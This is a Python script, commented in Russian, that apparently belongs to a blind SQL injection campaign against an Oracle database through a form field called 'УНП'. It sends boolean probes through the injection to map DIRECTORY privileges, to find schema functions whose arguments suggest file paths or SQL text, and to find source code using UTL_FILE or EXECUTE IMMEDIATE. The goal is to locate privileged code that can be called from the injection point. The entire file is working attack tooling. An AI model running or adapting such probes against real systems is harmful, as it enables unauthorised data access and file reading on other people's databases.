"""Дешёвые проверки вокруг привилегированного кода прикладной схемы (F-14).

Что уже доказано (exec_ident4–7): EXECUTE на UTL_FILE, UTL_HTTP и
DBMS_UTILITY выдан роли PUBLIC; маркеры UTL_FILE и EXECUTE IMMEDIATE
встречаются в строках USER_SOURCE с TYPE='FUNCTION' — то есть в коде
функций прикладной схемы. Функции прикладной схемы вызываются прямо из
выражения SELECT, то есть из точки инъекции.

Два ограничения канала определяют, что можно и что нельзя спрашивать:

  * условие помещается в 92 B — длинные выражения вроде
    MIN(NAME) ... INSTR(TEXT,'UTL_FILE') в этот лимит не влезают, и проба
    молча не выполняется (исключение о размере), а не отвечает «ложь»;
  * столбец TEXT — LONG: обращение к нему дорого (секунды на пробу),
    а чтение по USER_ARGUMENTS/USER_OBJECTS — дёшево (секунды, но без LONG).

Поэтому этот инструмент спрашивает словарь по дешёвым представлениям:
каталоги DIRECTORY (есть ли у сессии права на них) и сигнатуры функций
прикладной схемы (USER_ARGUMENTS) — есть ли у функции аргумент, который
выглядит как путь к файлу или как текст SQL.

Канал — слепой: условие подставляется в значение поля УНП.
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'exec_ident9.json')
LIMIT = pa.MAX_PAYLOAD - pp.OVERHEAD['or']

# Каталоги: UTL_FILE работает только с объектом DIRECTORY, на который у
# сессии есть права. Без прав на каталог читать файлы нечем, даже если
# EXECUTE на сам пакет выдан.
CATALOG_PROBES = [
    ('в базе есть объекты DIRECTORY',
     'EXISTS(SELECT 1 FROM ALL_DIRECTORIES)'),
    ('список каталогов читается',
     'EXISTS(SELECT 1 FROM ALL_DIRECTORIES WHERE DIRECTORY_NAME IS NOT NULL)'),
    ('сессия владеет каталогом DIRECTORY',
     "EXISTS(SELECT 1 FROM USER_OBJECTS WHERE OBJECT_TYPE='DIRECTORY')"),
    ('у сессии есть READ на каталоги',
     "EXISTS(SELECT 1 FROM USER_TAB_PRIVS WHERE PRIVILEGE='READ'"
     " AND TABLE_TYPE='DIRECTORY')"),
    ('у сессии есть WRITE на каталоги',
     "EXISTS(SELECT 1 FROM USER_TAB_PRIVS WHERE PRIVILEGE='WRITE'"
     " AND TABLE_TYPE='DIRECTORY')"),
    ('есть гранты PUBLIC на каталоги',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS WHERE TABLE_TYPE='DIRECTORY'"
     " AND GRANTEE='PUBLIC')"),
]

# Сигнатуры функций прикладной схемы: ищем аргумент, похожий на путь к
# файлу или на текст SQL. По нему находится сама функция, а её уже можно
# вызвать из инъекции.
ARG_NAMES = [
    'SQL', 'CMD', 'TXT', 'DIR', 'URL', 'SQLQ', 'TEXT', 'PATH', 'FILE',
    'QUERY', 'STMNT', 'SCRIPT', 'EXPR', 'BODY', 'INPUT', 'SRC', 'SQLCMD',
    'FILENAME', 'FILENAME_', 'FILEPATH', 'QUERYSQL', 'SQLTEXT', 'COMMAND',
    'STATEMENT', 'DIRECTORY', 'P_SQL', 'P_FILE', 'P_PATH', 'P_QUERY',
    'P_TEXT', 'V_SQL', 'V_FILE', 'V_PATH', 'SQL_QUERY', 'SQL_CMD',
]

# Сколько функций и сколько аргументов у них — размеры прикладной схемы.
COUNTS = [
    ('в схеме есть функции',
     "EXISTS(SELECT 1 FROM USER_ARGUMENTS WHERE POSITION=0)"),
    ('функции с аргументом VARCHAR2',
     "EXISTS(SELECT 1 FROM USER_ARGUMENTS WHERE POSITION=0"
     " AND INSTR(DATA_TYPE,'CHAR')!=0)"),
    ('функции с тремя и более аргументами',
     "EXISTS(SELECT 1 FROM USER_ARGUMENTS WHERE POSITION=3)"),
    ('функции с пятью и более аргументами',
     "EXISTS(SELECT 1 FROM USER_ARGUMENTS WHERE POSITION=5)"),
    ('в USER_SOURCE есть строка с UTL_FILE',
     "EXISTS(SELECT 1 FROM USER_SOURCE WHERE INSTR(TEXT,'UTL_FILE')!=0)"),
    ('в USER_SOURCE есть строка с EXECUTE IMM',
     "EXISTS(SELECT 1 FROM USER_SOURCE WHERE INSTR(TEXT,'EXECUTE IMM')!=0)"),
]


def truth(cond):
    """Истина/ложь по условию; None — проба не поместилась или не выполнилась."""
    if len(cond.encode('utf-8')) > LIMIT:
        log('  не помещается (%d B): %s' % (len(cond.encode('utf-8')), cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001
        log('  исключение %s: %s' % (type(exc).__name__, str(exc)[:60]))
        return None


def log(msg):
    print(msg, flush=True)


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Дешёвые проверки словаря: права на каталоги DIRECTORY и '
                 'сигнатуры функций прикладной схемы. Столбец TEXT — LONG, '
                 'обращение к нему дорого, поэтому объект ищется по '
                 'USER_ARGUMENTS, а не по тексту исходника.'),
        'catalog': [],
        'counts': [],
        'arguments': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in CATALOG_PROBES:
        value = truth(cond)
        state['catalog'].append({'probe': title, 'result': value})
        log('%-46s %s' % (title, value))
        save()

    for title, cond in COUNTS:
        value = truth(cond)
        state['counts'].append({'probe': title, 'result': value})
        log('%-46s %s' % (title, value))
        save()

    for arg in ARG_NAMES:
        cond = ("EXISTS(SELECT 1 FROM USER_ARGUMENTS WHERE ARGUMENT_NAME='%s')"
                % arg)
        value = truth(cond)
        state['arguments'].append({'argument': arg, 'result': value})
        if value:
            log('%-46s ИСТИНА' % ('аргумент %s' % arg))
        save()

    save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
